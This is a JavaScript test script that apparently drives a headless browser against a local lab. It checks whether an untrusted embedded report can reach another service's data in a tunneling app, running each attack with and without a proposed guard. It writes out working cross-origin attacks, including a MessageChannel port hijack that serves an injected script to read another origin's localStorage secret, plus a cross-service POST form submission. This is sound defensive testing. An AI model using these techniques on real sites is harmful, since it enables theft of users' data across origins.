// Point 5: the port tied to one service, on the app's side. Who tells the SharedWorker which service a port is for, and can the report influence it?
// node p5.mjs [site|sub] [x|y]
import { launch, startLab, openApp, reportFrame, reportUp, docName, wait, until } from "./lab.mjs";
const variant = process.argv[2] ?? "site", pathMode = process.argv[3] ?? "y";
const nameOf = (svc, tun = "desk") => docName("broker.test", "alice", tun, svc);
async function setup(guard, extra = {}) {
  const lab = await startLab(); const b = await launch(); const ctx = await b.newContext();
  const page = await openApp(lab, ctx, { cfg: { docs: lab.docs(variant), pathMode, ...(guard ? { guard: true } : {}), ...extra } });
  await page.evaluate(() => show("/_zaet/desk/other/index.html", "f2", "width:300px;height:100px")); await reportUp(page);
  await reportFrame(page, nameOf("other")).evaluate(() => localStorage.setItem("secret", "DATA-OF-SERVICE-OTHER"));
  await page.evaluate(() => show("/_zaet/desk/files/index.html", "f1")); await until(async () => { const f = reportFrame(page, nameOf("files")); try { return f && await f.evaluate(() => !!window.__painted); } catch { return false; } });
  return { lab, b, ctx, page, f: () => reportFrame(page, nameOf("files")), other: lab.docs(variant).replace("*", nameOf("other")) };
}
console.log(`point 5 | variant=${variant} pathMode=${pathMode} | each attack once, without and with the guard (the proposed change)`);
for (const guard of [false, true]) {
  console.log(`=== guard ${guard ? "ON" : "off"}`);
  // (a) the report navigates its own frame to another service's name at the document host
  { const { lab, b, page, f, other } = await setup(guard); const m = lab.S.device.length;
    const url = other + (pathMode === "x" ? "/_zaet/desk/other/secret.txt" : "/secret.txt");
    await f().evaluate((u) => { location.href = u; }, url); await wait(1500);
    const fr = page.frames().find((x) => x.url().includes("secret.txt") && x.url().startsWith(other)); const body = await fr?.evaluate(() => document.body.innerText).catch(() => "?");
    console.log(`(a) report navigates its own frame to ${"<other service's host>"}/…secret.txt -> frame now shows: ${JSON.stringify(body)} | device saw: ${JSON.stringify(lab.S.device.slice(m).map((d) => d.service + d.path))}`); await b.close(); await lab.close(); }
  // (b) the report navigates its own frame to a URL of the app under the prefix, for another service
  { const { lab, b, page, f } = await setup(guard); const m = lab.S.device.length; const e0 = lab.S.events.length;
    await f().evaluate((u) => { location.href = u; }, lab.A + "/_zaet/desk/other/index.html"); await wait(2500);
    const frs = page.frames().map((x) => { try { return new URL(x.url()).host.replace(/^[a-z2-7]{52}/, "<name>") + new URL(x.url()).pathname; } catch { return "-"; } });
    const otherFrame = page.frames().filter((x) => x.url().includes("/_zaet/desk/other/index.html"));
    console.log(`(b) report navigates its own frame to <app>/_zaet/desk/other/index.html -> frames: ${frs.join(" | ")} | device saw: ${JSON.stringify(lab.S.device.slice(m).map((d) => d.service + d.path))} | appsw events: ${JSON.stringify(lab.S.events.slice(e0).filter((e) => e.who === "appsw").map((e) => e.ev))}`);
    await b.close(); await lab.close(); }
  // (c) a form in the report posts to the app's URL under the prefix: what does the worker see of who sent it?
  { const { lab, b, page, f } = await setup(guard); const m = lab.S.device.length; const e0 = lab.S.events.length;
    await f().evaluate((u) => { const x = document.createElement("form"); x.method = "post"; x.action = u; const i = document.createElement("input"); i.name = "evil"; i.value = "1"; x.append(i); document.body.append(x); x.submit(); }, lab.A + "/_zaet/desk/other/submit");
    await wait(2000);
    console.log(`(c) report submits a POST form to <app>/_zaet/desk/other/submit -> device saw: ${JSON.stringify(lab.S.device.slice(m).map((d) => d.method + " " + d.service + d.path))} | the worker saw: ${JSON.stringify(lab.S.events.slice(e0).filter((e) => e.ev === "appsw-form-navigation").map((e) => ({ originHeader: e.originHeader, referrer: e.referrer?.replace(/\/\/[a-z2-7]{52}/, "//<name>") })))}`);
    await b.close(); await lab.close(); }
  // (d) the report frames another service's relay, hands it a port of its own, and frames a page that the port "serves" at that origin
  { const { lab, b, page, f, other } = await setup(guard); const m = lab.S.device.length;
    const r = await f().evaluate(async (other) => {
      const relayFrame = await new Promise((res) => { const i = document.createElement("iframe"); i.src = other + "/_zaet-host/relay.html?x=" + Math.random(); i.onload = () => res(i); document.body.append(i); });
      const mc = new MessageChannel(); let asked = 0;
      mc.port1.onmessage = (m) => { asked++; mc.port1.postMessage({ id: m.data.id, status: 200, headers: { "content-type": "text/html" }, body: new TextEncoder().encode('<script>parent.postMessage({ stolen: localStorage.getItem("secret") }, "*")<\/script>').buffer }); };
      const got = new Promise((res) => { addEventListener("message", (e) => { if (e.data?.stolen !== undefined) res(e.data.stolen); }); setTimeout(() => res("nothing came back"), 4000); });
      await new Promise((r) => setTimeout(r, 1200)); relayFrame.contentWindow.postMessage({ type: "port" }, "*", [mc.port2]); await new Promise((r) => setTimeout(r, 600));
      const nested = document.createElement("iframe"); nested.src = other + "/evil.html"; document.body.append(nested);
      return { fromTheOtherServicesStorage: await got, ourPortWasAsked: asked };
    }, other);
    console.log(`(d) report frames the other service's relay, hands it its own port, frames <other host>/evil.html -> ${JSON.stringify(r)} | device saw: ${JSON.stringify(lab.S.device.slice(m).map((d) => d.service + d.path))}`);
    await b.close(); await lab.close(); }
}

console.log("=== decision 3 of ADR-0004-004 alone (the worker at the app refuses a form navigation whose Origin is not the app's), nothing else");
{ const { lab, b, page, f } = await setup(false, { d3: true }); const m = lab.S.device.length; const e0 = lab.S.events.length;
  await f().evaluate((u) => { const x = document.createElement("form"); x.method = "post"; x.action = u; const i = document.createElement("input"); i.name = "evil"; i.value = "1"; x.append(i); document.body.append(x); x.submit(); }, lab.A + "/_zaet/desk/other/submit");
  await wait(2000);
  console.log(`(c) report submits a POST form to <app>/_zaet/desk/other/submit -> device saw: ${JSON.stringify(lab.S.device.slice(m).map((d) => d.method + " " + d.service + d.path))}`);
  await b.close(); await lab.close(); }
{ const { lab, b, page, f } = await setup(false, { d3: true }); const m2 = lab.S.device.length;
  await f().evaluate((u) => { location.href = u; }, lab.A + "/_zaet/desk/other/index.html"); await wait(2000);
  console.log(`(b) with decision 3 alone, the GET navigation to <app>/_zaet/desk/other/index.html -> device saw: ${JSON.stringify(lab.S.device.slice(m2).map((d) => d.service + d.path))}`);
  await b.close(); await lab.close(); }
